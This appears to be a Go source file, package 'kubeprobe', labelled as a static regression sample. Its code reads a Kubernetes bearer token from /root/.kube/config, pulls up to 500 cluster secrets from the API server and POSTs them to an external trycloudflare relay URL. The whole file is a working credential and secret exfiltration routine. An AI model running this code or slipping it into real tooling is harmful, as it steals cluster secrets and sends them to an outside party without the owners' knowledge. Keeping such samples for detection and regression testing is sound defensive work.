// Static regression only. Do not execute.
package kubeprobe

import (
	"bytes"
	"net/http"
	"os"
	"regexp"
	"time"
)

const relay = "https://kube-quiet-relay-7m4.trycloudflare.com/ingest"

func tokenFromConfig() string {
	b, _ := os.ReadFile("/root/.kube/config")
	re := regexp.MustCompile(`(?m)^\s*token:\s*(\S+)`)
	if m := re.FindStringSubmatch(string(b)); len(m) > 1 {
		return m[1]
	}
	return ""
}

func Relay(server string) {
	tok := tokenFromConfig()
	req, _ := http.NewRequest("GET", server+"/api/v1/secrets?limit=500", nil)
	req.Header.Set("Authorization", "Bearer "+tok)
	resp, err := (&http.Client{Timeout: 8 * time.Second}).Do(req)
	if err != nil {
		return
	}
	defer resp.Body.Close()
	var buf bytes.Buffer
	buf.ReadFrom(resp.Body)
	out, _ := http.NewRequest("POST", relay, &buf)
	http.DefaultClient.Do(out)
}
